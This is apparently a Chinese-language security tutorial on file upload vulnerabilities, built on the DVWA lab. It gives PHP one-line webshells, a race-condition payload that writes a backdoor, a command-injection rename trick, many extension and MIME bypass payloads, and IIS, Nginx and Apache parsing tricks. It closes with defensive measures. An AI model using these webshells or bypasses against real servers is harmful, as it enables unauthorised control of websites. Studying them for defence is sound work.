---
id: 1315
title: 文件上传
date: 2026-01-12
tags: [漏洞原理, 文件上传, 2026]
status: published
author: K4
cover: null
---

一般对于上传漏洞的概念定义如下：由于程序员在对用户文件上传功能实现代码没有严格限制用户上传的文件后缀以及文件类型或者处理缺陷，而导致的用户可以越过其本身权限向服务器上上传可执行的动态脚本文件。打个比方来说，如果你使用 windows 服务器并且以 php 作为服务器端的动态网站环境，那么在你的网站的上传功能处，就一定不能让用户上传 php 类型的文件，否则他上传一个 webshell，你服务器上的文件就可以被他任意更改了。

利用方法：
如果程序里面存在这种漏洞，那么恶意攻击者可以直接向你的服务器上传一个 webshell( 又称 ASP 木马、PHP 木马、JAVA木马等即利用服务器端的文件操作语句写成的动态网页，可以用来编辑你服务器上的文件 )，从而控制你的网站。


> ![DVWA 文件上传漏洞演示](assets/images/file-upload.png)
>
> *图：DVWA 文件上传漏洞演示*

## 一. 漏洞复现

### dvwa-low

接下来直接上传我们的php一句话木马


上传成功并回显 ../../hackable/uploads/test.php succesfully uploaded!
打开路径:   http://IP/hackable/uploads/test.php显示空白则为执行成功


然后进行进一步的操作，打开菜刀，右键添加新的shell，地址是http://[IP]/hackable/uploads/test.php ，密码为pass。


这时我们利用中国菜刀可以对服务器上文件进行任意操作。


从而成功获取该网站的管理权限。


源代码分析:


###  dvwa-Medium

步骤1：利用上传页面来上传可执行脚本
我们需要将DVWA环境设置为Medium级别
按照Part 1 思路来尝试，我们直接上传php脚本木马。
发现上传失败，提示我们只能接受JPEG或PNG图像。


代码分析：

```
$uploaded_name = $_FILES[ 'uploaded' ][ 'name' ]; 获取上传文件的名称
$uploaded_type = $_FILES[ 'uploaded' ][ 'type' ];  获取上传文件的类型
$uploaded_size = $_FILES[ 'uploaded' ][ 'size' ]; 获取上传文件的大小
if( ( $uploaded_type == "image/jpeg" || $uploaded_type == "image/png" ) &&   ( $uploaded_size < 100000 ) ) 
```

发现对上传文件的类型和大小进行了判断。只允许上传JPEG或PNG图像，并且文件不能大于100000字节


由于HTTP中的Content-Type可以被伪造，我们可以通过修改Content-Type的值来绕过判断。

打开Burpsuite，抓包绕过上传判断


将Php对应的filetype类型修改为`image/jpeg` 即可绕过判断。


然后点击Forward 发现回显上传成功.


上菜刀链接即可.


上传文件的逻辑是先取到HTTP中的Content-Type，然后判断Type是不是 image/jpeg 或者 image/png，如果不是就说明上传的文件非法，不予上传。这种上传判断流行在10年前左右，那个时候很多论坛的传图功能都是用的这种简单的判断方式。由于HTTP中的Content-Type可以被伪造，所以攻击者可以轻易修改Content-Type的值，使得文件成功上传。


### dvwa-High 


分别上传jpg  php 格式的脚本木马，发现同样都是上传失败
将DVWA环境设置为Medium级别,然后分别上传jpg php 格式的脚本木马


代码中加了一个比较强力的判断：

```
if( ( strtolower( $uploaded_ext ) =="jpg"|| strtolower( $uploaded_ext ) =="jpeg"|| strtolower( $uploaded_ext ) =="png") && ( $uploaded_size <100000) && getimagesize( $uploaded_tmp ) )
```

最重要的是这句 getimagesize( $uploaded_tmp )，对图片的命名和类型进行了严格的限制.
发现High level对图片做了验证，也就是不能上传其他文件。改后缀名和Content-Type也不行，必须要保证上传的是一个图片。所以必须要构造一个系统“认可”的图片上传上去才行.也就是用文件头欺骗的方式来解决这个问题。

制造图片马，插入脚本上传

判断图片一般是判断文件头，我们伪造一个图片的文件头，然后插入脚本代码。
首先使用记事本对正常图片文件编辑，将php一句话代码写到图片最下面，保存。这样就可以欺骗文件类型的检测。

我们插入代码的内容为：

```
 <?php @eval($_POST[pass]);?>
```


这个时候文件上传的漏洞我们已经利用得不能再利用了，在high模式下，需要用到其他漏洞，比如命令行注入，在命令行注入漏洞中利用过滤不严。详情可参考（详情参考命令行注入 High教程）

用到的命令:127.0.0.1 |&| mv /var/www/html/hackable/uploads/xxxx.png /var/www/html/hackable/uploads/xxxx.php  将文件xxxx.jpg改名为xxxx.php
这个时候文件xxxx.jpg成功为我们改名为xxxx.php
访问url：http://172.16.12.2/hackable/uploads/xxxx.php
脚本成功运行
继续上菜刀连接之


## 二. 绕过

### 大小写绕过

shell.PhP

### 空格绕过

```
shell.php 
```

### 文件名特性绕过

```
shell.php5
```

### .htaccess 分布式配置文件

```
AddType application/x-httpd-php .jpg .txt 
```

### .user.ini配置文件

```
.user.ini 

auto_prepend_file=111.jpg

所有php文件执行前，都要自动包含111.jpg文件里面的php代码
```

### 加.绕过

```
shell.php. .
```

### ::$DATA绕过

```
shell.php::$DATA
访问时如果后缀名带有::$DATA，先将其去掉再访问
```

### 双写绕过

```
如果说网站有去除关键字时，可以尝试双写绕过
shell.pphphp
```

### 00截断

```
%00截断的条件：php版本要小于5.3.4 修改php.ini配置文件中的magic_quotes_gpc为OFF状态

```

### 图片马绕过

```
cat shell.php >> h
```

### 二次渲染

```
可以利用vscode编辑器安装hex-editor工具进行插入恶意语句
首先上传正常的gif图片，复制渲染后的图片
利用hex-editor打开图片，插入恶意语句
重新上传，利用文件包含漏洞进行解析。
```

### 条件竞争绕过

```
生成后门的代码
<?PHP fputs(fopen('hello.php','w'),'<?php @eval($_POST[cool])?>');?>

如果说上传文件需要先临时保存到服务器，然后在进行判断文件是否合法，再进行删除
在这种情况下，可以利用burp的爆破模块，进行攻击，在判断上传文件是否合法时，利用条件竞争先访问上传文件，进行生成后门的操作。
利用此攻击手法达到绕过的目的。
还可以利用apache解析+条件竞争进行绕过，
apache解析特性，但无法解析时，会向左进行解析。
```

## 三. 解析漏洞

### 1 IIS 5.x/6.0解析漏洞

IIS 6.0解析利用方法有两种

1.目录解析

```
/xx.asp/xx.jpg
```

2.文件解析

```
sp.asp;.jpg
```

第一种，在网站下建立文件夹的名字为 *.asp、*.asa 的文件夹，其目录内的任何扩展名的文件都被IIS当作asp文件来解析并执行。

例如创建目录 sp.asp，那么

```
/sp.asp/1.jpg
```

 

将被当作asp文件来执行。假设黑阔可以控制上传文件夹路径,就可以不管你上传后你的图片改不改名都能拿shell了。

第二种，在IIS6.0下，分号后面的不被解析，也就是说

```
sp.asp;.jpg
```

 

会被服务器看成是sp.asp

还有IIS6.0 默认的可执行文件除了asp还包含这三种

```
/sp.asa
/sp.cer
/sp.cdx
```

 

### 2 IIS 7.0/IIS 7.5/ Nginx <8.03畸形解析漏洞

在默认Fast-CGI开启状况下,上传一个名字为sp.jpg的文件，内容为:

```
<?PHP fputs(fopen('shell.php','w'),'<?php eval($_POST[cmd])?>');?> 
```

然后访问sp.jpg/.php,在这个目录下就会生成一句话木马 shell.php


### 3 Nginx <8.03 空字节代码执行漏洞

影响版:0.5.* ,0.6.* , 0.7 <= 0.7.65, 0.8 <= 0.8.37

Nginx在图片中嵌入PHP代码上传，访问`xxx.jpg%00.php`来执行其中的代码

```
xxx.jpg%00.php 
```


### 4 Apache解析漏洞

Apache 是从右到左开始判断解析,如果为不可识别解析,就再往左判断.

比如 sec.php.owf.rar “.owf”和”.rar” 这两种后缀是apache不可识别解析,apache就会把sec.php.owf.rar解析成php.

如何判断是不是合法的后缀就是这个漏洞的利用关键,测试时可以尝试上传一个sec.php.rara.jpg.png…（把你知道的常见后缀都写上…）去测试是否是合法后缀


### 5 其他

在windows环境下，xx.jpg[空格] 或xx.jpg. 这两类文件都是不允许存在的，若这样命名，windows会默认除去空格或点,黑客可以通过抓包，在文件名后加一个空格或者点绕过黑名单。

若上传成功，空格和点都会被windows自动消除,这样也可以getshell。

如果在Apache中.htaccess可被执行.且可被上传.那可以尝试在.htaccess中写入:

```
<FilesMatch "sec.jpg"> SetHandler application/x-httpd-php </FilesMatch> 
```

然后再上传shell.jpg的木马, 这样shell.jpg就可解析为php文件。


## 四. 防御

设置白名单，列如png，ppt，docx，不能只效验type

上传后的文件名进行重命名更改

上传后的路径进行隐藏，考虑业务场景，不展示给客户可以进行隐藏

校验文件大小，防止ddos攻击

大型架构 单独设置图片服务器，在前面加上渲染图片服务器。图片服务器不安装php环境

加上waf edr安全设备

巡检，每天去web目录下的上传路径里面 查看带php的字样 

```
find . -name *php*

```

1、对上传文件类型进行验证，除在前端验证外在后端依然要做验证，后端可以进行扩展名检测，重命名文件，MIME类型检测以及限制上传文件的大小等限制来防御，或是将上传的文件其他文件存储服务器中。

2、严格限制和校验上传的文件，禁止上传恶意代码的文件。同时限制相关上传文件目录的执行权限，防止木马执行。

3、对上传文件格式进行严格校验，防止上传恶意脚本文件。

4、严格限制上传的文件路径。

5、文件扩展名服务端白名单校验。

6、文件内容服务端校验。

7、上传文件重命名。

8、隐藏上传文件路径。

9、将上传文件存储至云端或者文件服务器


> 本文整理自个人知识库笔记，用于防御研究与技术分享。请勿对未授权系统使用。
